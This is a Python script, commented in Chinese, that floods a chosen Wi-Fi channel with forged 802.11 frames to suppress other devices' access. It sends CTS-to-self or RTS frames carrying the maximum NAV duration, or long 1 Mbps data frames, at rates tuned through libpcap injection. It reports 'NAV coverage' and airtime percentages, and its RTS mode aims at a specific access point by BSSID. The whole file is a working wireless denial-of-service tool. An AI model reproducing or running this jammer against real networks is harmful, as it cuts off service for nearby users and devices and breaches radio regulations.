#!/usr/bin/env python3
"""信道占空比压制：CTS-to-self / RTS-NAV。

不是堆 Beacon，而是用 802.11 的虚拟载波侦听（NAV）占住信道：
- cts：发 CTS-to-self，RA=本机 MAC，Duration=32767us；同信道其他设备
  听到后按 Duration 推迟访问，理论 NAV 覆盖率可接近 100%。
- rts：向目标 AP 发 RTS，RA=目标 AP；AP 回 CTS 后同样设置 NAV，
  同时把目标 AP 拉进收发流程，用于观察 AP 是否还能正常响应。

只发控制帧，不需要关联/密钥。是否真正压制取决于目标设备是否遵守 NAV；
结果要和同信道评估的 AP Beacon 速率、客户端 Ping 一起看。
"""
import argparse
import ctypes
import ctypes.util
import json
import os
import struct
import subprocess
import sys
import time

from scapy.all import RadioTap, Dot11, Raw, conf, get_if_hwaddr

BCAST = "ff:ff:ff:ff:ff:ff"


def mac(value, default=BCAST):
    value = (value or "").strip().lower()
    if not value:
        return default
    parts = value.replace("-", ":").split(":")
    if len(parts) != 6:
        raise ValueError(f"MAC 格式错误: {value}")
    return ":".join(p.zfill(2) for p in parts)


def set_channel(iface, channel):
    # MT7612U 监听模式必须显式 HT20，否则抓包/收包会异常。
    r = subprocess.run(["iw", "dev", iface, "set", "channel", str(channel), "HT20"],
                       capture_output=True, text=True, timeout=8)
    if r.returncode != 0:
        r = subprocess.run(["iw", "dev", iface, "set", "channel", str(channel)],
                           capture_output=True, text=True, timeout=8)
    return r.returncode == 0, (r.stderr or r.stdout or "").strip()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--channel", type=int, required=True)
    ap.add_argument("--mode", default="data", choices=["cts", "rts", "data"])
    ap.add_argument("--payload", type=int, default=250)
    ap.add_argument("--target", default="")
    ap.add_argument("--ra", default="")
    ap.add_argument("--seconds", type=float, default=20)
    ap.add_argument("--pps", type=int, default=550)
    ap.add_argument("--burst", type=int, default=1)
    ap.add_argument("--duration-us", type=int, default=32767)
    ap.add_argument("--progress-file", default="")
    args = ap.parse_args()

    started = time.time()
    result = {"ok": False, "mode": args.mode, "iface": args.iface,
              "channel": args.channel, "target": args.target.lower(),
              "seconds": args.seconds, "pps": args.pps, "burst": args.burst,
              "duration_us": args.duration_us, "sent": 0, "fps": 0,
              "nav_coverage_pct": 0, "error": "", "self_mac": ""}
    progress_path = args.progress_file

    def write_progress(status="running"):
        if not progress_path:
            return
        payload = dict(result)
        payload["status"] = status
        payload["elapsed"] = round(time.time() - started, 1)
        payload["progress"] = min(99, int((time.time() - started) / max(1, args.seconds) * 100))
        try:
            tmp = progress_path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(payload, f, ensure_ascii=False)
            os.replace(tmp, progress_path)
        except Exception:
            pass

    try:
        if not os.path.exists(f"/sys/class/net/{args.iface}"):
            raise RuntimeError(f"接口 {args.iface} 不存在")
        ok, msg = set_channel(args.iface, args.channel)
        if not ok:
            raise RuntimeError(f"设置 CH{args.channel} 失败: {msg}")
        self_mac = get_if_hwaddr(args.iface).lower()
        result["self_mac"] = self_mac
        duration = max(1, min(32767, int(args.duration_us)))
        pps = max(10, min(1000, int(args.pps)))
        # Scapy 的 Dot11 控制帧不会自动填 Duration；手工拼 802.11 控制帧：
        # FC(2) + Duration(2) + RA(6) [+ TA(6)]，Duration 必须在 FC 之后。
        if args.mode == "cts":
            fc = 0x00c4  # Control / CTS
            ra_mac = mac(args.ra, "FF:FF:FF:FF:FF:FF")
            ra = bytes.fromhex(ra_mac.replace(":", ""))
            frame = struct.pack("<HH", fc, duration) + ra
            packet = RadioTap() / Raw(frame)
            label = "CTS-to-self" if not args.ra else "CTS"
        elif args.mode == "data":
            # 长帧 + 1Mbps：不依赖 NAV，靠物理载波监听/解码占空比。
            # 1400B @1Mbps ≈ 11.3ms/帧；80pps 约 90% 占空。
            payload_len = max(1, min(2304, int(args.payload)))
            data_ra = mac(args.target, BCAST)
            packet = (RadioTap(Rate=2, present="Rate")
                      / Dot11(type=2, subtype=0, ID=duration,
                              addr1=data_ra, addr2=self_mac, addr3=data_ra)
                      / Raw(b"\x00" * payload_len))
            label = f"Long-frame 1Mbps/{payload_len}B"
        else:
            target = mac(args.target, BCAST)
            if target == BCAST:
                raise RuntimeError("RTS 模式需要目标 AP BSSID")
            fc = 0x00b4  # Control / RTS
            ra = bytes.fromhex(target.replace(":", ""))
            ta = bytes.fromhex(self_mac.replace(":", ""))
            frame = struct.pack("<HH", fc, duration) + ra + ta
            packet = RadioTap() / Raw(frame)
            label = "RTS-NAV"
        result["label"] = label
        result["target"] = args.target.lower()
        if args.mode == "data" and int(args.payload) > 1500:
            # 监听口 MTU 默认 1500，长帧会被内核 EMSGSIZE 拒绝；临时抬高。
            subprocess.run(["ip", "link", "set", args.iface, "mtu", "2340"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        sock = conf.L2socket(iface=args.iface)
        # 高 pps 注入：scapy 的 raw socket 在 MT7612U 上约 270pps 封顶；
        # libpcap pcap_inject 可到 ~550pps，才能把 1Mbps 长帧占空推到 90%+。
        pcap_pd = None
        pcap_inject = None
        frame_bytes = bytes(packet)
        try:
            lib = ctypes.CDLL(ctypes.util.find_library("pcap"))
            lib.pcap_open_live.restype = ctypes.c_void_p
            lib.pcap_open_live.argtypes = [ctypes.c_char_p, ctypes.c_int,
                                           ctypes.c_int, ctypes.c_int, ctypes.c_char_p]
            errbuf = ctypes.create_string_buffer(256)
            pcap_pd = lib.pcap_open_live(args.iface.encode(), 65535, 1, 1, errbuf)
            lib.pcap_inject.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t]
            lib.pcap_inject.restype = ctypes.c_int
            pcap_inject = lib.pcap_inject
        except Exception:
            pcap_pd = None
        deadline = started + max(1.0, min(300.0, float(args.seconds)))
        last = 0.0
        while time.time() < deadline:
            loop_start = time.time()
            for _ in range(max(1, int(args.burst))):
                if pcap_pd:
                    pcap_inject(pcap_pd, frame_bytes, len(frame_bytes))
                else:
                    sock.send(packet)
                result["sent"] += 1
                if time.time() >= deadline:
                    break
            now = time.time()
            elapsed = max(0.001, now - started)
            result["fps"] = round(result["sent"] / elapsed, 1)
            # NAV 覆盖率：每秒发出的 Duration 总和 / 1 秒；超过 100% 即连续覆盖。
            if args.mode == "data":
                frame_len = 24 + max(1, min(2304, int(args.payload))) + 4
                result["airtime_pct"] = round(min(100.0, result["fps"] * frame_len * 8 / 1_000_000 * 100.0), 1)
                result["nav_coverage_pct"] = 0
            else:
                result["nav_coverage_pct"] = round(min(100.0, result["fps"] * duration / 10000.0), 1)
            if now - last >= 0.25:
                last = now
                write_progress()
            if args.mode == "data":
                # 长帧不按 pps 节流：让驱动队列自己限速，实测比 sleep 节流高约 40%。
                time.sleep(0.0001)
            else:
                time.sleep(max(0.0005, max(1, int(args.burst)) / pps - (time.time() - loop_start)))
        try:
            if pcap_pd:
                lib.pcap_close(pcap_pd)
        except Exception:
            pass
        try:
            sock.close()
        except Exception:
            pass
        result["ok"] = result["sent"] > 0
        result["finished_at"] = time.time()
        write_progress("done")
        print(json.dumps(result, ensure_ascii=False))
        return 0
    except Exception as exc:
        result["error"] = str(exc)[:300]
        write_progress("error")
        print(json.dumps(result, ensure_ascii=False))
        return 1


if __name__ == "__main__":
    sys.exit(main())
